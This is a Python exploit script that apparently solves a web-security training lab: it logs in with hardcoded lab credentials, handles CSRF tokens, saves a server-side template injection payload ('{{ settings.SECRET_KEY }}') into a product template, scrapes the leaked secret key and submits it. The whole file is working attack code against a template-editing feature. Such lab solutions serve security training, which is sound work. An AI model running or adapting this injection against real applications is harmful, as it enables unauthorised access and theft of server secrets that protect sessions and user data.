import requests
import sys
import urllib3
import time
import re
from bs4 import BeautifulSoup
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}


def get_csrf_token(s, url):
    r = s.get(url, verify=False, proxies=proxies, timeout=10)
    soup = BeautifulSoup(r.text, "html.parser")
    token = soup.find("input", {"name": "csrf"})
    if token:
        return token["value"]
    return None

def login(s, url, username, password):
    login_page = url + "/login"
    csrf = get_csrf_token(s, login_page)
    data = {"username": username, "password": password}
    if csrf:
        data["csrf"] = csrf
    r = s.post(login_page, data=data, verify=False, proxies=proxies, timeout=10)
    if f"Your username is: {username}" in r.text:
        return True
    print(f"[-] Login response snippet: {r.text[:300]}")
    return False

def ssti(s, url):
    payload = "{{ settings.SECRET_KEY }}"
    csrf = get_csrf_token(s, url + "/product/template?productId=1")
    data = {"csrf": csrf, "template": f"{payload}", "template-action": "save"}
    r = s.post(url + "/product/template?productId=1",
               verify=False, proxies=proxies, data=data, timeout=10)
    print("[*] Performing SSTI to retrieve secret key")
    print(f"[+] Payload is: {payload}")
    if r.status_code == 200 or r.status_code == 302:
        return True
    return False

def get_key(s, url):
    r = s.get(url + "/product?productId=1", verify=False, proxies=proxies, timeout=10)
    match = re.search(r"[a-z0-9]{32}", r.text)
    if match:
        key = match.group(0)
        print(f"[+] Secret key: {key}")
        return key
    print("[-] Secret key not found")
    return None

def submit_answer(s, url, key):
    data = {"answer": key}
    r = s.post(url + "/submitSolution", data=data, verify=False, proxies=proxies, timeout=10)
    return r

def check_solved(s, url, retries=5, delay=1.5):
    for attempt in range(retries):
        r = s.get(url + "/", verify=False, proxies=proxies, timeout=10)
        if "Congratulations" in r.text:
            print("[+] Lab solved!")
            return True
        if attempt < retries - 1:
            time.sleep(delay)
    print("[-] Lab not solved yet")
    return False

def main():
    if len(sys.argv) != 2:
        print(f"[+] Usage: {sys.argv[0]} <URL>")
        sys.exit(0)

    url = sys.argv[1].strip().rstrip("/")
    s = requests.Session()

    if not login(s, url, "content-manager", "C0nt3ntM4n4g3r"):
        return False

    if not ssti(s, url):
        print("[-] Item template not updated")
        return False

    key = get_key(s, url)
    if not key:
        return False

    submit_answer(s, url, key)

    return check_solved(s, url)

if __name__ == "__main__":
    sys.exit(0 if main() else 1)